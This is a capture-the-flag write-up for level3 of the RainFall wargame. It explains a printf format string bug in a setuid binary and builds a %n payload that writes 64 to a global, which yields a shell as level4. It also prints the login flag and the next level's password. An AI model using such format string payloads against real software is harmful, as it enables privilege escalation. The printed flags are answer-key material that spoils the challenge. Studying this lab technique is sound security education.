# level3

| | |
| --- | --- |
| login | `level3` / `492deb0e7d14c4b5695173cca843c4384fe52d0857c2b0718e1a521a4d33ec02` (level2's flag) |
| next pass (level4) | `b209ea91ad69ef36f2cf0fcbbc24c739fd10464cf545b20bea8572ebdc3c36fa` |

Setuid binary owned by level4. Feed it a line, it parrots it back:

```bash
level3@RainFall:~$ echo hi | ./level3
hi
```

A program that echoes input is a program that printed it, and the only question is how. Hand it
a `%x`:

```bash
level3@RainFall:~$ echo '%x %x %x' | ./level3
200 b7fd1ac0 b7ff37d0
```

It didn't print `%x`, it interpreted it. Format string bug: our input is the format argument to
`printf`, so we get to speak printf.

`v()` reads a line and prints it straight (see `source`):

```
80484c7:  call fgets
80484d5:  call printf              ; printf(buf), no format of its own
80484da:  mov  eax,ds:0x804988c    ; a global, call it m
80484df:  cmp  eax,0x40            ; m must equal 64...
...
8048513:  call system             ; ...to reach system("/bin/sh")
```

So there's a global `m` at `0x804988c`, initialised to 0, and if I make it exactly 64 the
program hands over a shell. `printf` with an attacker-controlled format is the tool: `%n` writes
the number of characters printed so far to a pointer argument. Point it at `m`, make the count
64.

## finding the offset

`%n` takes its target from the stack, so I need the slot holding a pointer I control. Plant a
marker and count:

```bash
level3@RainFall:~$ python -c 'print "AAAA" + ".%x"*12' | ./level3
AAAA.200.b7fd1ac0.b7ff37d0.41414141....
```

`41414141` (our `AAAA`) lands on the 4th conversion, so `%4$...` addresses the first 4 bytes of
the buffer.

## the write

Put `m`'s address at the front (the pointer `%4$n` will use), print exactly 60 more characters
so the total hits 64, then fire `%n`:

```
[\x8c\x98\x04\x08]  %60d      %4$n
 addr of m (4 ch)   +60 ch    write 64 -> m
```

```bash
level3@RainFall:~$ (python /tmp/l3_exploit.py; cat) | ./level3
id
uid=2022(level3) ... euid=2025(level4) ...
cat /home/user/level4/.pass
```

`m` is now 64, the `cmp` passes, `system("/bin/sh")` runs with euid level4.
